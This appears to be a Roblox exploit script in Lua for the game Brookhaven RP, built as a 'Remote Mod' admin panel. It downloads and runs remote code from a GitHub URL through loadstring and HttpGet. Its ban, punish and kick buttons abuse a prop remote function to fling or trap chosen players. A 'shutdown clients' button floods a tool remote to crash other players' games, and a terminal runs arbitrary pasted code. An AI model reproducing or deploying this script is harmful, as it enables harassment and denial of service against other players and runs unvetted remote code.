print("Welcome to the Panel")

wait(5)

print(" ")
warn("oficial version is in https://raw.githubusercontent.com/magnesiumv2/PromptR/refs/heads/main/PromptR.txt")

wait(1)

warn("this is a secure and different script to Brookhaven RP")
local User = game:GetService("Players").LocalPlayer
local WindUI = loadstring(game:HttpGet("https://raw.githubusercontent.com/magnesiumv2/PromptR/refs/heads/main/main.lua.txt"))()

local Window = WindUI:CreateWindow({
    Title = "Brookhaven RP (Remote Mod):(User$"..User.DisplayName..")-[!]",
    Size = UDim2.fromOffset(550, 380),
    Theme = "Dark"
})

local MainTab = Window:Tab({
    Title = "Principal",
})

local InputAlvos = MainTab:Input({
    Title = "Select a Player to Administrate",
    Desc = "the Player will be punished from yours commands",
    Callback = function(OpcaoSelecionada)
        if OpcaoSelecionada == "" then 
            AlvoSelecionado = ""
            return 
        end
        
        local argumento = string.lower(OpcaoSelecionada)
        local Players = game:GetService("Players")
        local LocalPlayer = Players.LocalPlayer

        local jogadorEncontrado = nil
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= LocalPlayer then
                if string.find(string.lower(p.Name), argumento) or string.find(string.lower(p.DisplayName), argumento) then
                    jogadorEncontrado = p.Name
                    break
                end
            end
        end

        if jogadorEncontrado then
            AlvoSelecionado = jogadorEncontrado
        else
            AlvoSelecionado = OpcaoSelecionada
        end
    end
})

local ListaBanidos = {}

local BanParagraph = MainTab:Paragraph({
    Title = "Banneds",
    Desc = "404"
})

local function AtualizarTextoBanidos()
    local nomes = {}
    for _, nome in pairs(ListaBanidos) do
        table.insert(nomes, nome)
    end
    if #nomes > 0 then
        BanParagraph:SetDesc(" " .. table.concat(nomes, ", ") .. " ")
    else
        BanParagraph:SetDesc("404")
    end
end

MainTab:Button({
    Title = ":ban",
    Callback = function()
        if not AlvoSelecionado or AlvoSelecionado == "" then return end
        
        local Players = game:GetService("Players")
        local WorkspaceCom = workspace:FindFirstChild("WorkspaceCom")
        local target = nil
        
        for _, player in pairs(Players:GetPlayers()) do
            if string.find(string.lower(player.Name), string.lower(AlvoSelecionado)) == 1 or string.find(string.lower(player.DisplayName), string.lower(AlvoSelecionado)) == 1 then
                target = player
                break
            end
        end
        
        if target then
            local trafficCones = WorkspaceCom and WorkspaceCom:FindFirstChild("001_TrafficCones")
            if not trafficCones then return end
            
            local targetUserId = target.UserId
            if ListaBanidos[targetUserId] then return end
            
            ListaBanidos[targetUserId] = target.Name
            AtualizarTextoBanidos()
            
            task.spawn(function()
                while ListaBanidos[targetUserId] do
                    local currentTarget = Players:GetPlayerByUserId(targetUserId)
                    if currentTarget and currentTarget.Character and currentTarget.Character:FindFirstChild("HumanoidRootPart") then
                        local character = currentTarget.Character
                        local targetHRP = character.HumanoidRootPart
                        local humanoid = character:FindFirstChildOfClass("Humanoid")
                        
                        if humanoid and humanoid.Health > 0 then
                            local velocidade = targetHRP.AssemblyLinearVelocity
                            local destinoPunishCFrame = targetHRP.CFrame
                            
                            if humanoid.Sit or character:FindFirstChild("Seat") or character:FindFirstChild("VehicleSeat") or humanoid.SeatPart then
                                destinoPunishCFrame = CFrame.new(99999999999999, -501, -9999999999999999)
                                local cadeiraFisica = humanoid.SeatPart or character:FindFirstChild("Seat") or character:FindFirstChild("VehicleSeat")
                                if cadeiraFisica and cadeiraFisica:IsA("BasePart") then
                                    pcall(function()
                                        if cadeiraFisica.Anchored then
                                            cadeiraFisica.Anchored = false
                                        end
                                    end)
                                end
                            else
                                local baseCFrame = targetHRP.CFrame
                                local pernaDireita = character:FindFirstChild("RightLeg") or character:FindFirstChild("RightLowerLeg") or character:FindFirstChild("Right Leg")
                                if pernaDireita and pernaDireita:IsA("BasePart") then
                                    baseCFrame = pernaDireita.CFrame
                                end
                                
                                if velocidade.Magnitude > 1 then
                                    destinoPunishCFrame = baseCFrame + (velocidade * 0.15)
                                else
                                    destinoPunishCFrame = baseCFrame
                                end
                            end
                            
                            local props = trafficCones:GetChildren()
                            if #props > 0 then
                                for _, prop in pairs(props) do
                                    if not ListaBanidos[targetUserId] then break end
                                    local setCFrameRemote = prop:FindFirstChild("SetCurrentCFrame")
                                    if setCFrameRemote and setCFrameRemote:IsA("RemoteFunction") then
                                        task.spawn(function()
                                            pcall(function()
                                                setCFrameRemote:InvokeServer(destinoPunishCFrame)
                                            end)
                                        end)
                                    end
                                end
                            end
                        end
                    end
                    task.wait(0.1)
                end
            end)
        end
    end
})

MainTab:Button({
    Title = ":unban",
    Callback = function()
        ListaBanidos = {}
        AtualizarTextoBanidos()
    end
})

MainTab:Button({
    Title = ":punish",
    Callback = function()
        if AlvoSelecionado ~= "" then
            local Players = game:GetService("Players")
            local WorkspaceCom = workspace:FindFirstChild("WorkspaceCom")
            
            local targetPlayer = nil
            for _, player in pairs(Players:GetPlayers()) do
                if string.find(string.lower(player.Name), string.lower(AlvoSelecionado)) or string.find(string.lower(player.DisplayName), string.lower(AlvoSelecionado)) then
                    targetPlayer = player
                    break
                end
            end
            
            if targetPlayer then
                local trafficCones = WorkspaceCom and WorkspaceCom:FindFirstChild("001_TrafficCones")
                
                if trafficCones then
                   warn(" ")

                    if _G.PunishAtivo then 
                        _G.PunishAtivo = false 
                        task.wait(0.1) 
                    end
                    _G.PunishAtivo = true

                    task.spawn(function()
                        while _G.PunishAtivo and targetPlayer and targetPlayer.Parent == Players and targetPlayer.Character and targetPlayer.Character:FindFirstChild("HumanoidRootPart") do
                            local character = targetPlayer.Character
                            local targetHRP = character.HumanoidRootPart
                            local humanoid = character:FindFirstChildOfClass("Humanoid")
                            
                            if humanoid and humanoid.Health <= 0 then
                                break
                            end
                            
                            -- Padrão caso o alvo não tenha perna (R6/R15 Fallback)
                            local destinoPunishCFrame = targetHRP.CFrame
                            
                            if humanoid and (humanoid.Sit or character:FindFirstChild("Seat") or character:FindFirstChild("VehicleSeat") or humanoid.SeatPart) then
                                destinoPunishCFrame = CFrame.new(99999999999999, -501, -9999999999999999)
                                
                                local cadeiraFisica = humanoid.SeatPart or character:FindFirstChild("Seat") or character:FindFirstChild("VehicleSeat")
                                if cadeiraFisica and cadeiraFisica:IsA("BasePart") then
                                    pcall(function()
                                        if cadeiraFisica.Anchored then
                                            cadeiraFisica.Anchored = false
                                        end
                                    end)
                                end
                            else
                                -- Se NÃO estiver sentado, puxa a perna direita (Compatível com R6 e R15)
                                local pernaDireita = character:FindFirstChild("RightLeg") 
                                    or character:FindFirstChild("RightLowerLeg") 
                                    or character:FindFirstChild("Right Leg")
                                
                                if pernaDireita and pernaDireita:IsA("BasePart") then
                                    destinoPunishCFrame = pernaDireita.CFrame
                                end
                            end
                            
                            local props = trafficCones:GetChildren()
                            
                            if #props > 0 then
                                for _, prop in pairs(props) do
                                    if not _G.PunishAtivo or not (targetPlayer.Character and targetPlayer.Character:FindFirstChild("HumanoidRootPart")) then break end
                                    
                                    local setCFrameRemote = prop:FindFirstChild("SetCurrentCFrame")
                                    if setCFrameRemote and setCFrameRemote:IsA("RemoteFunction") then
                                        task.spawn(function()
                                            pcall(function()
                                                setCFrameRemote:InvokeServer(destinoPunishCFrame)
                                            end)
                                        end)
                                    end
                                end
                            end
                            task.wait(0.1) 
                        end
                        
                        if _G.PunishAtivo then
                            warn(" ")
                            _G.PunishAtivo = false
                        end
                    end)
                else
                    warn(" ")
                end
            else
                warn(" ")
            end
        else
warn(" ")
end
    end
})

local AlvosPersistentes = {}

MainTab:Button({
    Title = ":kick",
    Callback = function()
        if not AlvoSelecionado or AlvoSelecionado == "" then return end
        
        local Players = game:GetService("Players")
        local WorkspaceCom = workspace:FindFirstChild("WorkspaceCom")
        local targetPlayer = nil
        
        for _, player in pairs(Players:GetPlayers()) do
            if string.find(string.lower(player.Name), string.lower(AlvoSelecionado)) == 1 or string.find(string.lower(player.DisplayName), string.lower(AlvoSelecionado)) == 1 then
                targetPlayer = player
                break
            end
        end
        
        if targetPlayer then
            local trafficCones = WorkspaceCom and WorkspaceCom:FindFirstChild("001_TrafficCones")
            if not trafficCones then return end
            if AlvosPersistentes[targetPlayer.UserId] then return end
            
            AlvosPersistentes[targetPlayer.UserId] = true
            
            task.spawn(function()
                while targetPlayer and targetPlayer.Parent == Players and AlvosPersistentes[targetPlayer.UserId] do
                    local character = targetPlayer.Character
                    if character and character:FindFirstChild("HumanoidRootPart") then
                        local targetHRP = character.HumanoidRootPart
                        local humanoid = character:FindFirstChildOfClass("Humanoid")
                        if humanoid and humanoid.Health > 0 then
                            local destinoPunishCFrame = targetHRP.CFrame
                            if humanoid.Sit or character:FindFirstChild("Seat") or character:FindFirstChild("VehicleSeat") or humanoid.SeatPart then
                                destinoPunishCFrame = CFrame.new(99999999999999, -501, -9999999999999999)
                                local cadeiraFisica = humanoid.SeatPart or character:FindFirstChild("Seat") or character:FindFirstChild("VehicleSeat")
                                if cadeiraFisica and cadeiraFisica:IsA("BasePart") then
                                    pcall(function()
                                        if cadeiraFisica.Anchored then
                                            cadeiraFisica.Anchored = false
                                        end
                                    end)
                                end
                            else
                                local pernaDireita = character:FindFirstChild("RightLeg") or character:FindFirstChild("RightLowerLeg") or character:FindFirstChild("Right Leg")
                                if pernaDireita and pernaDireita:IsA("BasePart") then
                                    destinoPunishCFrame = pernaDireita.CFrame
                                end
                            end
                            local props = trafficCones:GetChildren()
                            if #props > 0 then
                                for _, prop in pairs(props) do
                                    if not AlvosPersistentes[targetPlayer.UserId] then break end
                                    local setCFrameRemote = prop:FindFirstChild("SetCurrentCFrame")
                                    if setCFrameRemote and setCFrameRemote:IsA("RemoteFunction") then
                                        task.spawn(function()
                                            pcall(function()
                                                setCFrameRemote:InvokeServer(destinoPunishCFrame)
                                            end)
                                        end)
                                    end
                                end
                            end
                        end
                    end
                    task.wait(0.1) 
                end
            end)
        end
    end
})

MainTab:Button({
    Title = ":shutdown clients",
    Callback = function()
        local player = game:GetService("Players").LocalPlayer
        if not player then return end
        local replicatedStorage = game:GetService("ReplicatedStorage")

        local character = player.Character or player.CharacterAdded:Wait()
        local rootpart = character:WaitForChild("HumanoidRootPart", 10)
        if not rootpart then return end
        local oldcf = rootpart.CFrame

        local re = replicatedStorage:FindFirstChild("RE")
        local toolRemote = re and re:FindFirstChild("1Too1l")
        if not toolRemote then return end

        warn("Crashing Clients")

        task.spawn(function()
            for m = 1, 1110 do
                task.spawn(function()
                    if toolRemote:IsA("RemoteFunction") then
                        toolRemote:InvokeServer("PickingTools", "FireHose")
                    else
                        toolRemote:FireServer("PickingTools", "FireHose")
                    end
                end)

                local backpack = player:FindFirstChild("Backpack")
                if backpack then
                    local fireHose = backpack:FindFirstChild("FireHose")
                    if fireHose and fireHose:FindFirstChild("ToolSound") then
                        fireHose.ToolSound:FireServer("FireHose", "DestroyFireHose")
                    end
                end
                if m % 15 == 0 then task.wait(0.3) end
            end
        end)

        task.wait(0.3)
        player.CharacterRemoving:Wait()
        local newCharacter = player.CharacterAdded:Wait()
        local newRootPart = newCharacter:WaitForChild("HumanoidRootPart", 15)
        local humanoid = newCharacter:WaitForChild("Humanoid", 15)

        if newRootPart and humanoid then
            task.wait(0.7)
            humanoid:ChangeState(Enum.HumanoidStateType.Physics)
            newRootPart.CFrame = oldcf
            newRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
        end

        task.wait(0.5)

        local backpack = player:WaitForChild("Backpack", 10)
        if backpack then
            local items = backpack:GetChildren()
            local equipCount = 0
            for i = 1, #items do
                local item = items[i]
                if item:IsA("Tool") and item.Name == "FireHose" then
                    equipCount = equipCount + 1
                    task.defer(function() item.Parent = newCharacter end)
                    if equipCount % 8 == 0 then task.wait(0.02) end 
                end
            end
        end
        task.wait(0.5)
    end
})

local Utility = Window:Tab({
   Title = "Utilities",
})

local BruteResistance = false
Utility:Button({
   Title = "Anti FlingBall",
   Callback = function()
if not BruteResistance then
    BruteResistance = true
    task.spawn(function()
        while BruteResistance do
            local pasta = workspace:FindFirstChild("WorkspaceCom") and workspace.WorkspaceCom:FindFirstChild("001_SoccerBalls")
            if pasta then
                for _, v in ipairs(pasta:GetDescendants()) do
                    if v:IsA("BasePart") then v.CanCollide = false end
                end
            end
            task.wait(0.2)
        end
    end)
end
   end
})

Utility:Button({
   Title = "Disable Anti FlingBall",
   Callback = function()
BruteResistance = false
local pasta = workspace:FindFirstChild("WorkspaceCom") and workspace.WorkspaceCom:FindFirstChild("001_SoccerBalls")
if pasta then
    for _, v in ipairs(pasta:GetDescendants()) do
        if v:IsA("BasePart") then v.CanCollide = true end
    end
end
end
})

Utility:Button({
   Title = "console",
   Callback = function()
game:GetService("StarterPlayer"):SetCore("DevConsoleVisible", true)
end
})

Utility:Button({
   Title = "Terminal",
   Callback = function()
local PlayerGui = game:GetService("Players").LocalPlayer.PlayerGui

local Prompt = Instance.new("ScreenGui")
Prompt.Name = "Terminal"
Prompt.ResetOnSpawn = false
Prompt.Parent = PlayerGui

local Entry = Instance.new("Frame")
Entry.Name = "Prompt"
Entry.Parent = Prompt
Entry.Position = UDim2.new(0, 100, 0, -5)
Entry.Size = UDim2.new(0, 800, 0,500)
Entry.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Entry.BackgroundTransparency = 0

local CommandView = Instance.new("ScrollingFrame")
CommandView.Name = "Command View"
CommandView.Parent = Entry
CommandView.BackgroundTransparency = 1
CommandView.Size = UDim2.new(0, 800, 0, 500)

local commandBar = Instance.new("TextBox")
commandBar.Name = "cmdbar"
commandBar.Parent = CommandView
commandBar.Position = UDim2.new(0, 0, 0, 0)
commandBar.Text = ""
commandBar.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
commandBar.BackgroundTransparency = 1
commandBar.TextWrap = true
commandBar.Size = UDim2.new(0, 800, 0, 500)
commandBar.MultiLine = true
commandBar.PlaceholderText = "~#"
commandBar.ClearTextOnFocus = false
commandBar.TextColor3 = Color3.fromRGB(255, 255, 255)
commandBar.TextSize = 15
commandBar.TextXAlignment = Enum.TextXAlignment.Left
commandBar.TextYAlignment = Enum.TextYAlignment.Top

local Executeline = Instance.new("TextButton")
Executeline.Name = "Enter"
Executeline.Parent = Entry
Executeline.Position = UDim2.new(0, -20, 0, 0)
Executeline.Size = UDim2.new(0, 20, 0, 500)
Executeline.Text = ">_"
Executeline.TextColor3 = Color3.fromRGB(255, 255, 255)
Executeline.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Executeline.BackgroundTransparency = 0
Executeline.MouseButton1Click:Connect(function()
local codigo =  commandBar.Text
        if codigo == "" then return end

        local sucesso, erro = pcall(function()
            local func = loadstring(codigo)
            if func then
                func()
            else
                error("Syntax Error: The provided code is invalid.")
            end
        end)

        if sucesso then
            print(" ")
        else
            warn("[PmtR]: " .. tostring(erro))
        end
    end)

local Exit = Instance.new("TextButton")
Exit.Name = "Exit"
Exit.Parent = Prompt
Exit.Active = true
Exit.Draggable = true
Exit.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Exit.Size = UDim2.new(0, 20, 0, 20)
Exit.Text = "X"
Exit.TextColor3 = Color3.fromRGB(255, 255, 255)
Exit.MouseButton1Click:Connect(function()
game:GetService("Players").LocalPlayer.PlayerGui.Terminal.Prompt.Visible = false
end)

local Exit1 = Instance.new("TextButton")
Exit1.Name = "Exit"
Exit1.Parent = Prompt
Exit1.Active = true
Exit1.Draggable = true
Exit1.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Exit1.Size = UDim2.new(0, 20, 0, 20)
Exit1.Text = ">_"
Exit1.TextColor3 = Color3.fromRGB(255, 255, 255)
Exit1.MouseButton1Click:Connect(function()
game:GetService("Players").LocalPlayer.PlayerGui.Terminal.Prompt.Visible = true
end)
end
})
